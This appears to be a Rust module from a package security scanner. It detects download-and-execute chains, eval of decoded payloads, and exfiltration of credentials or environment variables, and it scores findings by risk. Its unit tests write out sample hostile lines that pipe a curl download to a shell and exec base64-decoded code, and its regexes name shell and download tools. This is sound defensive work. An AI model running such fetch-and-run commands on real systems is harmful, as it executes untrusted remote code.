    let code: Vec<(usize, &str)> = code
        .iter()
        .filter(|(_, line)| line.len() <= FLOW_MAX_LINE)
        .copied()
        .collect();
    let code = &code[..];
    let near = |a: usize, b: usize| a.abs_diff(b) <= FLOW_WINDOW;
    if !code.iter().any(|(_, l)| flow.fetch.is_match(l)) {
        return;
    }
    // The first line matching `re` that is at or after `from` and within the window.
    let after = |re: &Regex, from: usize| {
        let start = code.partition_point(|(n, _)| *n < from);
        code[start..]
            .iter()
            .take_while(|(n, _)| near(*n, from))
            .find(|(_, line)| re.is_match(line))
            .copied()
    };
    // Every fetch is a possible start of the chain.
    let fetches: Vec<usize> = code
        .iter()
        .filter(|(_, l)| flow.fetch.is_match(l))
        .map(|(n, _)| *n)
        .take(200)
        .collect();
    // `child_process` must be in the file for a JavaScript exec, or a regular
    // expression's `.exec(` would count.
    let uses_child_process =
        lang != Lang::Js || code.iter().any(|(_, l)| l.contains("child_process"));
    let mut add =
        |rule: &'static str, category: &'static str, line: usize, text: &str, note: String| {
            if scan.findings.iter().any(|f| f.rule == rule) {
                return;
            }
            let shown = format!("{} ({note})", text.trim());
            push_finding(
                scan,
                per_rule,
                rule,
                category,
                "High",
                path,
                line,
                &shown,
                0,
                shown.len(),
                false,
            );
        };

    let mut runs: HashMap<usize, RunContext> = HashMap::new();
    let assigned = assignments(code);
    for &f in &fetches {
        let Some((write_line, write_text)) = after(&flow.write, f) else {
            continue;
        };
        if !uses_child_process {
            continue;
        }
        let path_arg = write_path_argument(lang, flow, write_text);
        // Earlier values of the names in the written path (bounded).
        let sources: Vec<&str> = name_regex()
            .find_iter(&path_arg)
            .map(|m| m.as_str())
            .filter_map(|name| assigned.get(name))
            .flat_map(|values| {
                let before = values.partition_point(|(n, _)| *n < write_line);
                values[..before]
                    .iter()
                    .rev()
                    .take(RUN_CONTEXT_VALUES)
                    .map(|(_, v)| *v)
                    .collect::<Vec<_>>()
            })
            .take(8)
            .collect();
        // The first run after the write that is tied to it. What a run line
        // starts does not depend on the fetch, so it is worked out once per line.
        let first = code.partition_point(|(n, _)| *n < write_line);
        let hit = code[first..]
            .iter()
            .take_while(|(n, _)| near(*n, write_line))
            .find(|(n, line)| {
                (flow.exec.is_match(line)
                    || (lang == Lang::Python && is_setup && flow.exec_loose.is_match(line)))
                    && runs
                        .entry(*n)
                        .or_insert_with(|| RunContext::of(line, &assigned, *n))
                        .is_tied_to_with(&path_arg, &sources)
            });
        if let Some(&(exec_line, exec_text)) = hit {
            add(
                "Download written to disk and run",
                "download-exec",
                exec_line,
                exec_text,
                format!("downloaded at line {f}, written at line {write_line}"),
            );
            break;
        }
    }
    for &f in &fetches {
        if let Some((eval_line, eval_text)) = after(&flow.eval, f) {
            add(
                "Download passed to code evaluation",
                "download-exec",
                eval_line,
                eval_text,
                format!("downloaded at line {f}"),
            );
            break;
        }
    }
    if let Some((cred_line, cred_text)) = credential_read {
        if let Some((send_line, _)) = code
            .iter()
            .find(|(n, l)| near(*n, cred_line) && flow.send.is_match(l))
            .copied()
        {
            add(
                "Credential file sent over the network",
                "exfiltration",
                cred_line,
                cred_text,
                format!("request body built at line {send_line}"),
            );
        }
    }
    // The environment must be in the value that is sent (a line that builds
    // it), close to the send; handing it to a child process is not a send.
    let env = code.iter().find(|(n, line)| {
        flow.env_whole.is_match(line)
            && flow.env_sink.is_match(line)
            && !flow.env_child.is_match(line)
            && code
                .iter()
                .any(|(m, l)| m.abs_diff(*n) <= FLOW_ENV_WINDOW && flow.send.is_match(l))
    });
    if let Some((env_line, env_text)) = env.copied() {
        let send_line = code
            .iter()
            .filter(|(m, l)| m.abs_diff(env_line) <= FLOW_ENV_WINDOW && flow.send.is_match(l))
            .map(|(m, _)| *m)
            .next()
            .unwrap_or(env_line);
        add(
            "Environment sent over the network",
            "exfiltration",
            env_line,
            env_text,
            format!("request body built at line {send_line}"),
        );
    }
}

/// The part of a write call that names where the data goes: the first
/// argument of a JavaScript write, the destination of `urlretrieve`, the
/// first argument of `open`, or the object a `Path` write is called on.
fn write_path_argument(lang: Lang, flow: &FlowRegexes, line: &str) -> String {
    let Some(m) = flow.write.find(line) else {
        return line.to_string();
    };
    let head = &line[..m.start()];
    let call = m.as_str();
    if call.contains(".write_bytes(") || call.contains(".write_text(") {
        return head.to_string();
    }
    // Arguments of the call, up to the closing parenthesis at its own depth.
    let open = line[m.start()..].find('(').map(|i| m.start() + i + 1);
    let Some(open) = open else {
        return line.to_string();
    };
    let mut args: Vec<String> = vec![String::new()];
    let mut depth = 0i32;
    let mut quote: Option<char> = None;
    for c in line[open..].chars() {
        if let Some(q) = quote {
            args.last_mut().expect("one argument").push(c);
            if c == q {
                quote = None;
            }
            continue;
        }
        match c {
            '\'' | '"' | '`' => {
                quote = Some(c);
                args.last_mut().expect("one argument").push(c);
            }
            '(' | '[' | '{' => {
                depth += 1;
                args.last_mut().expect("one argument").push(c);
            }
            ')' | ']' | '}' => {
                depth -= 1;
                if depth < 0 {
                    break;
                }
                args.last_mut().expect("one argument").push(c);
            }
            ',' if depth == 0 => args.push(String::new()),
            _ => args.last_mut().expect("one argument").push(c),
        }
    }
    let index = if lang == Lang::Python && call.contains("urlretrieve") {
        1
    } else {
        0
    };
    args.get(index).cloned().unwrap_or_else(|| line.to_string())
}

fn name_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"[A-Za-z_$][\w$]*").expect("name regex"))
}

fn literal_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"'([^']{4,})'|"([^"]{4,})"|`([^`]{4,})`"#).expect("literal regex")
    })
}

fn interpreter_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)\b(sh|bash|zsh|dash|node|nodejs|python3?|perl|ruby|chmod|powershell)\b")
            .expect("interpreter regex")
    })
}

/// The most text taken from earlier assignments when a run's command is followed back.
const RUN_CONTEXT_MAX: usize = 4_000;
/// How many earlier values of one name are taken.
const RUN_CONTEXT_VALUES: usize = 3;

/// Every `name = value` of a file by name, in line order (line number, value).
type Assignments<'a> = HashMap<&'a str, Vec<(usize, &'a str)>>;

fn assignments<'a>(code: &[(usize, &'a str)]) -> Assignments<'a> {
    let mut map: Assignments<'a> = HashMap::new();
    for (n, line) in code {
        let t = line.trim_start();
        let t = t
            .strip_prefix("const ")
            .or_else(|| t.strip_prefix("let "))
            .or_else(|| t.strip_prefix("var "))
            .unwrap_or(t);
        let Some((left, right)) = t.split_once('=') else {
            continue;
        };
        let left = left.trim();
        // A module import is not the value of a path or a command, however
        // it is spelled (`require`, `await import`, `__importStar`).
        let is_import = right.contains("require(")
            || right.contains("require (")
            || right.contains("import(")
            || right.contains("__import__(");
        if right.starts_with('=') || is_import {
            continue;
        }
        let is_name = |s: &str| name_regex().find(s).is_some_and(|m| m.as_str() == s);
        if is_name(left) {
            map.entry(left).or_default().push((*n, right));
        } else if left.contains(',') {
            // `fd, path = tempfile.mkstemp()`: every name holds a part of it.
            for part in left.split(',').map(str::trim).take(4) {
                if is_name(part) {
                    map.entry(part).or_default().push((*n, right));
                }
            }
        }
    }
    map
}

/// Names that say nothing about which file a path names. They never tie a run
/// to a write, except as the whole destination (`open(path, 'wb')`).
const PATH_NOISE: &[&str] = &[
    "path",
    "join",
    "os",
    "tmpdir",
    "dirname",
    "__dirname",
    "__filename",
    "process",
    "env",
    "require",
    "fs",
    "resolve",
    "Path",
    "tempfile",
    "gettempdir",
    "mkdtemp",
    "str",
    "self",
    "this",
    "const",
    "let",
    "var",
    "new",
    "basename",
    "name",
    "sync",
    "String",
    "format",
];

fn dotted_chain_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"^[A-Za-z_$][\w$]*(\.[A-Za-z_$][\w$]*)+$").expect("chain regex"))
}

/// What a run line starts: the line itself plus, one assignment back, the
/// values of the names it uses. A run is of the thing that was written when
/// it shares a name or a string literal with the path of the write, or when
/// it starts a shell or an interpreter (or `chmod`). A generic runner that
/// starts whatever it is given is not tied to a cache file written elsewhere.
struct RunContext {
    text: String,
    names: std::collections::HashSet<String>,
    starts_interpreter: bool,
    /// The run line itself (not an earlier assignment) hands a variable or an
    /// expression to the call, not only fixed text.
    has_variable: bool,
}

impl RunContext {
    fn of(exec_line: &str, assigned: &Assignments<'_>, exec_number: usize) -> Self {
        let mut text = exec_line.to_string();
        // One step back through `name = ...` for the names the run uses: the
        // last few values given to each name before the run, and only a
        // bounded amount of text, so the cost does not grow with the file.
        let used: std::collections::BTreeSet<&str> = name_regex()
            .find_iter(exec_line)
            .map(|m| m.as_str())
            .collect();
        for name in used {
            let Some(values) = assigned.get(name) else {
                continue;
            };
            let before = values.partition_point(|(n, _)| *n < exec_number);
            for (_, right) in values[..before].iter().rev().take(RUN_CONTEXT_VALUES) {
                let room = RUN_CONTEXT_MAX.saturating_sub(text.len());
                let mut end = right.len().min(room);
                while !right.is_char_boundary(end) {
                    end -= 1;
                }
                text.push(' ');
                text.push_str(&right[..end]);
            }
        }
        // `node:child_process` names a module, not the interpreter.
        let starts_interpreter = interpreter_regex().is_match(&text.replace("node:", ""));
        let names = name_regex()
            .find_iter(&text)
            .map(|m| m.as_str().to_string())
            .collect();
        Self {
            text,
            names,
            starts_interpreter,
            has_variable: names_a_variable(exec_line),
        }
    }

    fn is_tied_to(&self, path_arg: &str) -> bool {
        self.is_tied_to_with(path_arg, &[])
    }

    /// `sources` are the earlier values of the names in the written path: the
    /// file descriptor of `os.write(fd, ...)` and the path of the run come
    /// from one `tempfile.mkstemp()`, and a path kept in a variable is
    /// spelled out as a literal in the run.
    fn is_tied_to_with(&self, path_arg: &str, sources: &[&str]) -> bool {
        // A shell or interpreter is started on something that is not fixed
        // text: a variable or an expression. `spawn('node', ['build.js'])` next
        // to an unrelated cache write names nothing that was written.
        if self.starts_interpreter && self.has_variable {
            return true;
        }
        if sources.iter().any(|source| {
            let source = source.trim();
            source.len() >= 8 && source.contains('(') && self.text.contains(source)
        }) {
            return true;
        }
        if sources.iter().any(|source| {
            literal_regex().captures_iter(source).any(|c| {
                let lit = c
                    .get(1)
                    .or_else(|| c.get(2))
                    .or_else(|| c.get(3))
                    .map_or("", |m| m.as_str());
                !lit.is_empty() && self.text.contains(lit)
            })
        }) {
            return true;
        }
        let dest = path_arg.trim();
        // A destination kept in a field (`self.path`, `this.path`, `opts.out`)
        // is tied when the run names the same field.
        if dotted_chain_regex().is_match(dest) {
            return contains_chain(&self.text, dest);
        }
        // The same expression written again (`path.join(os.tmpdir(), name)`)
        // names the same file, whatever words it is made of.
        if dest.len() >= 8 && dest.contains(['(', '+', '/']) && self.text.contains(dest) {
            return true;
        }
        let names = &self.names;
        // A destination that is one bare variable is tied by that name, even
        // if the name is a common one (`path`, `name`).
        let bare = !dest.is_empty() && name_regex().find(dest).is_some_and(|m| m.as_str() == dest);
        if name_regex()
            .find_iter(path_arg)
            .map(|m| m.as_str())
            .any(|w| (bare || !PATH_NOISE.contains(&w)) && names.contains(w))
        {
            return true;
        }
        literal_regex().captures_iter(path_arg).any(|c| {
            let lit = c
                .get(1)
                .or_else(|| c.get(2))
                .or_else(|| c.get(3))
                .map_or("", |m| m.as_str());
            !lit.is_empty() && self.text.contains(lit)
        })
    }
}

/// Identifiers that are not a variable handed to a call.
const NOT_A_VARIABLE: &[&str] = &[
    "true",
    "false",
    "null",
    "undefined",
    "True",
    "False",
    "None",
    "await",
    "async",
    "new",
    "return",
    "const",
    "let",
    "var",
    "cp",
    "subprocess",
    "child_process",
    "childProcess",
    "asyncio",
    "PIPE",
    "STDOUT",
    "DEVNULL",
    "inherit",
    "ignore",
    "pipe",
    "utf8",
    "utf",
];

/// Whether the run line hands anything but fixed text to the call: a name that
/// is not a callee, a key, a module or a keyword, or a `${...}` / `{...}`
/// expansion. String literals are taken out first.
fn names_a_variable(line: &str) -> bool {
    let mut rest = String::with_capacity(line.len());
    let mut quote: Option<char> = None;
    let mut fstring = false;
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        match quote {
            Some(q) => {
                if c == '\\' {
                    chars.next();
                } else if c == q {
                    quote = None;
                } else if (q == '`' && c == '$' && chars.peek() == Some(&'{'))
                    || (fstring && c == '{')
                {
                    // An expansion inside a literal is an expression.
                    return true;
                }
            }
            None => {
                if matches!(c, '\'' | '"' | '`') {
                    let prefix = rest.chars().next_back();
                    let before_prefix = rest.chars().rev().nth(1);
                    fstring = matches!(prefix, Some('f' | 'F'))
                        && !before_prefix.is_some_and(|b| b.is_alphanumeric() || b == '_');
                    quote = Some(c);
                    rest.push(' ');
                } else {
                    rest.push(c);
                }
            }
        }
    }
    name_regex().find_iter(&rest).any(|m| {
        let name = m.as_str();
        let before = rest[..m.start()].trim_end().chars().next_back();
        let after = rest[m.end()..].trim_start();
        let callee_or_key = after.starts_with('(')
            || (after.starts_with(':') && !after.starts_with("::"))
            || (after.starts_with('=') && !after.starts_with("=="));
        // `node_child_process_1`, `fs_1`: a compiled module binding.
        let module_binding = name
            .trim_end_matches(|c: char| c.is_ascii_digit())
            .ends_with('_')
            && name.len() > 2;
        before != Some('.')
            && !callee_or_key
            && !NOT_A_VARIABLE.contains(&name)
            && !PATH_NOISE.contains(&name)
            && !module_binding
    })
}

/// Whether `text` holds the dotted name `chain` as a whole name (not as part
/// of a longer one such as `myself.pathname`).
fn contains_chain(text: &str, chain: &str) -> bool {
    let is_name = |c: char| c.is_alphanumeric() || c == '_' || c == '$';
    text.match_indices(chain).any(|(at, _)| {
        let before = text[..at].chars().next_back();
        let after = text[at + chain.len()..].chars().next();
        !before.is_some_and(|c| is_name(c) || c == '.') && !after.is_some_and(is_name)
    })
}

fn setup_network_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(urlopen|urlretrieve|requests\.(get|post)|\bwget\b|\bcurl\b)").expect("regex")
    })
}

#[allow(clippy::too_many_arguments)]
fn push_finding(
    scan: &mut FileScan,
    per_rule: &mut HashMap<&'static str, usize>,
    rule: &'static str,
    category: &'static str,
    severity: &'static str,
    path: &str,
    line_number: usize,
    line: &str,
    start: usize,
    end: usize,
    in_comment: bool,
) {
    if scan.findings.len() >= MAX_PER_FILE {
        return;
    }
    let seen = per_rule.entry(rule).or_insert(0);
    if *seen >= MAX_PER_RULE_PER_FILE {
        return;
    }
    *seen += 1;
    scan.findings.push(SourceFinding {
        rule: rule.to_string(),
        category: category.to_string(),
        severity: severity.to_string(),
        file: path.to_string(),
        line: line_number,
        evidence: evidence_window(line, start, end),
        in_comment,
    });
}

/// Edit distance between two names: insertions, deletions, substitutions and
/// transposition of adjacent characters each cost 1.
pub fn edit_distance(a: &str, b: &str) -> usize {
    let a: Vec<char> = a.chars().collect();
    let b: Vec<char> = b.chars().collect();
    // Three rolling rows (the transposition looks two rows back).
    let mut older = vec![0usize; b.len() + 1];
    let mut previous: Vec<usize> = (0..=b.len()).collect();
    let mut current = vec![0usize; b.len() + 1];
    for i in 1..=a.len() {
        current[0] = i;
        for j in 1..=b.len() {
            let cost = usize::from(a[i - 1] != b[j - 1]);
            let mut best = (previous[j] + 1)
                .min(current[j - 1] + 1)
                .min(previous[j - 1] + cost);
            if i > 1 && j > 1 && a[i - 1] == b[j - 2] && a[i - 2] == b[j - 1] {
                best = best.min(older[j - 2] + 1);
            }
            current[j] = best;
        }
        std::mem::swap(&mut older, &mut previous);
        std::mem::swap(&mut previous, &mut current);
    }
    previous[b.len()]
}

/// Order of severities, higher is worse.
pub fn severity_rank(severity: &str) -> u8 {
    match severity {
        "Critical" => 4,
        "High" => 3,
        "Medium" => 2,
        "Low" => 1,
        _ => 0,
    }
}

/// Risk points the source findings add to a package's score (at most 80).
pub fn source_findings_score(findings: &[SourceFinding]) -> f32 {
    let worst = findings
        .iter()
        .map(|f| severity_rank(&f.severity))
        .max()
        .unwrap_or(0);
    let mut score = 0.0f32;
    if worst >= 4 {
        score += 40.0;
    }
    if findings.iter().any(|f| severity_rank(&f.severity) == 3)
        || (worst >= 4 && findings.iter().filter(|f| f.severity == "Critical").count() > 1)
    {
        score += 25.0;
    }
    if findings.iter().any(|f| f.severity == "Medium") {
        score += 8.0;
    }
    // Several independent kinds of behaviour are worse than one repeated.
    let categories: HashSet<&str> = findings
        .iter()
        .filter(|f| severity_rank(&f.severity) >= 3)
        .map(|f| f.category.as_str())
        .collect();
    score += 5.0 * (categories.len().saturating_sub(1).min(3) as f32);
    // A High finding that is a download-and-run, a credential read or an
    // exfiltration endpoint is the payload of an attack, not a style problem:
    // it alone puts the package at High, wherever in the package it sits.
    if findings.iter().any(|f| {
        severity_rank(&f.severity) >= 3
            && !f.in_comment
            && matches!(
                f.category.as_str(),
                "download-exec" | "credential-theft" | "exfiltration" | "backdoor" | "unsafe-path"
            )
    }) {
        score = score.max(60.0);
    }
    score.min(80.0)
}

/// Counts of findings by severity.
pub fn count_by_severity(findings: &[SourceFinding]) -> serde_json::Value {
    let mut counts = [0usize; 4];
    for finding in findings {
        match finding.severity.as_str() {
            "Critical" => counts[0] += 1,
            "High" => counts[1] += 1,
            "Medium" => counts[2] += 1,
            _ => counts[3] += 1,
        }
    }
    serde_json::json!({
        "critical": counts[0], "high": counts[1], "medium": counts[2], "low": counts[3]
    })
}

/// Sort findings worst first, then by file and line.
pub fn sort_findings(findings: &mut [SourceFinding]) {
    findings.sort_by(|a, b| {
        severity_rank(&b.severity)
            .cmp(&severity_rank(&a.severity))
            .then_with(|| a.file.cmp(&b.file))
            .then_with(|| a.line.cmp(&b.line))
    });
}

/// Heuristic: the argument looks like a registry package name or `name@version`
/// rather than a path, and no such path exists.
pub fn looks_like_registry_spec(raw: &str) -> bool {
    let raw = raw.trim();
    if raw.is_empty()
        || raw.starts_with('/')
        || raw.starts_with('.')
        || raw.starts_with('~')
        || raw.contains('\\')
        || raw.contains(' ')
        || raw.contains("://")
    {
        return false;
    }
    let slashes = raw.matches('/').count();
    // `express`, `lodash@4.17.4`, `requests==2.5.0`, `@scope/name`, `@scope/name@1.2.3`.
    if raw.starts_with('@') {
        return slashes == 1;
    }
    slashes == 0 && !raw.contains(':')
}

#[cfg(test)]
mod tests {
    use super::*;

    /// A command built from the destination is followed one assignment back wherever the
    /// assignment is, only before the run, and only a bounded amount of text is taken.
    #[test]
    fn a_run_is_followed_back_one_assignment_with_a_bounded_amount_of_text() {
        let at = |gap: usize, late: bool| {
            let mut lines: Vec<(usize, String)> = Vec::new();
            if !late {
                lines.push((1, "const cmd = 'sh ' + dest".to_string()));
            }
            lines.extend((0..gap).map(|i| (i + 2, format!("const v{i} = {i}"))));
            let run = gap + 2;
            lines.push((run, "cp.spawn(cmd, args)".to_string()));
            if late {
                lines.push((run + 1, "const cmd = 'sh ' + dest".to_string()));
            }
            let code: Vec<(usize, &str)> = lines.iter().map(|(n, l)| (*n, l.as_str())).collect();
            RunContext::of("cp.spawn(cmd, args)", &assignments(&code), run)
        };
        // The shell in `cmd` is seen near the run and far above it, not below it.
        assert!(at(3, false).is_tied_to("'/tmp/cache.json'"));
        assert!(at(5_000, false).is_tied_to("'/tmp/cache.json'"));
        assert!(!at(3, true).is_tied_to("'/tmp/cache.json'"));
        // Long or many assignments to a name the run uses do not make the text grow.
        let long = format!("a = [{}]", "q,".repeat(450));
        let mut lines: Vec<(usize, String)> = (1..=500).map(|n| (n, long.clone())).collect();
        lines.push((501, "spawn(a, b)".to_string()));
        let code: Vec<(usize, &str)> = lines.iter().map(|(n, l)| (*n, l.as_str())).collect();
        let context = RunContext::of("spawn(a, b)", &assignments(&code), 501);
        assert!(
            context.text.len() <= "spawn(a, b)".len() + RUN_CONTEXT_VALUES * 1_000,
            "{}",
            context.text.len()
        );
    }

    /// A destination kept in a field ties a run that names the same field, and only that.
    #[test]
    fn a_field_destination_is_tied_by_the_whole_field_name() {
        let run = |line: &str| RunContext::of(line, &Assignments::new(), 1);
        assert!(run("subprocess.Popen([self.path])").is_tied_to("self.path"));
        assert!(run("cp.execFile(this.path)").is_tied_to(" this.path "));
        assert!(!run("subprocess.run(cmd, cwd=self.root)").is_tied_to("self.path"));
        assert!(!run("subprocess.run(myself.pathname)").is_tied_to("self.path"));
        assert!(!run("subprocess.run(other.self.path)").is_tied_to("self.path"));
        // A module spelled `node:child_process` is not the node interpreter.
        assert!(
            !run("require('node:child_process').spawn(command, args)").is_tied_to("'/tmp/c.json'")
        );
        assert!(run("spawn('node', [script])").is_tied_to("'/tmp/c.json'"));
    }

    #[test]
    fn registry_specs_are_recognised() {
        for spec in [
            "express",
            "lodash@4.17.4",
            "@scope/name",
            "requests==2.5.0",
            "Django",
        ] {
            assert!(looks_like_registry_spec(spec), "{spec}");
        }
        for spec in ["/tmp/x.tgz", "./x", "~/x", "dir/x.tgz", "C:\\x", ""] {
            assert!(!looks_like_registry_spec(spec), "{spec}");
        }
    }

    #[test]
    fn js_rules_report_file_line_and_evidence() {
        let src = "const a = 1;\nrequire('child_process').exec('curl http://example.invalid/p.sh | sh');\neval(Buffer.from('AAAA','base64').toString());\n";
        let scan = scan_source(Lang::Js, "index.js", src.as_bytes());
        let rules: Vec<(&str, usize)> = scan
            .findings
            .iter()
            .map(|f| (f.rule.as_str(), f.line))
            .collect();
        assert!(rules.contains(&("Download piped to a shell or interpreter", 2)));
        assert!(rules.contains(&("Process execution module", 2)));
        assert!(rules.contains(&("Eval of decoded payload", 3)));
        assert!(scan.findings.iter().all(|f| f.file == "index.js"));
    }

    #[test]
    fn python_rules_and_imports() {
        let src = "import os, subprocess\nfrom base64 import b64decode\nexec(base64.b64decode('AAAA'))\nsubprocess.call('curl http://x.invalid | sh', shell=True)\n";
        let scan = scan_source(Lang::Python, "pkg/mod.py", src.as_bytes());
        assert!(scan
            .findings
            .iter()
            .any(|f| f.rule == "Exec of decoded payload" && f.line == 3));
        assert!(scan
            .findings
            .iter()
            .any(|f| f.severity == "Critical" && f.line == 4));
        assert!(scan.imports.contains(&"subprocess".to_string()));
    }

    #[test]
    fn benign_code_is_quiet() {
        let src = "const re = /a(b)/;\nconst m = re.exec('ab');\nmodule.exports = function sum(a, b) { return a + b; };\n";
        assert!(scan_source(Lang::Js, "i.js", src.as_bytes())
            .findings
            .is_empty());
    }

    #[test]
    fn metadata_entries_are_recognised() {
        assert!(is_metadata_entry("package/._package.json"));
        assert!(!is_metadata_entry("pax_global_header"));
        assert!(is_metadata_entry("__MACOSX/x/y"));
        assert!(!is_metadata_entry("package/package.json"));
    }
}

#[cfg(test)]
mod tar_budget_tests {
    use super::*;
    use std::io::Write;

    #[test]
    fn zero_blocks_past_the_stream_budget_stop_the_walk_and_say_so() {
        let dir = std::env::temp_dir().join(format!("fs-zero-budget-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("z.tar");
        let mut builder = tar::Builder::new(Vec::new());
        let mut h = tar::Header::new_ustar();
        h.set_path("a.txt").unwrap();
        h.set_size(2);
        h.set_cksum();
        builder.append(&h, &b"hi"[..]).unwrap();
        let mut bytes = builder.into_inner().unwrap();
        bytes.extend(vec![0u8; 8 * 1024 * 1024]);
        let mut h = tar::Header::new_ustar();
        h.set_path("evil.js").unwrap();
        h.set_size(2);
        h.set_cksum();
        bytes.extend_from_slice(h.as_bytes());
        bytes.extend_from_slice(b"hi");
        bytes.extend(vec![0u8; 510]);
        bytes.extend(vec![0u8; 1024]);
        std::fs::File::create(&path)
            .unwrap()
            .write_all(&bytes)
            .unwrap();
        let mut seen = Vec::new();
        let walk = walk_tar_budget(&path, ContainerKind::Tar, 1024 * 1024, &mut |item| {
            seen.push(item.path);
            Ok(true)
        })
        .unwrap();
        assert!(walk.cut);
        assert_eq!(seen, ["a.txt"]);
        // Within the budget everything is read and nothing is reported cut.
        let mut seen = Vec::new();
        let walk = walk_tar_budget(&path, ContainerKind::Tar, 64 * 1024 * 1024, &mut |item| {
            seen.push(item.path);
            Ok(true)
        })
        .unwrap();
        assert!(!walk.cut && walk.resumed && !walk.unterminated);
        assert_eq!(seen, ["a.txt", "evil.js"]);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
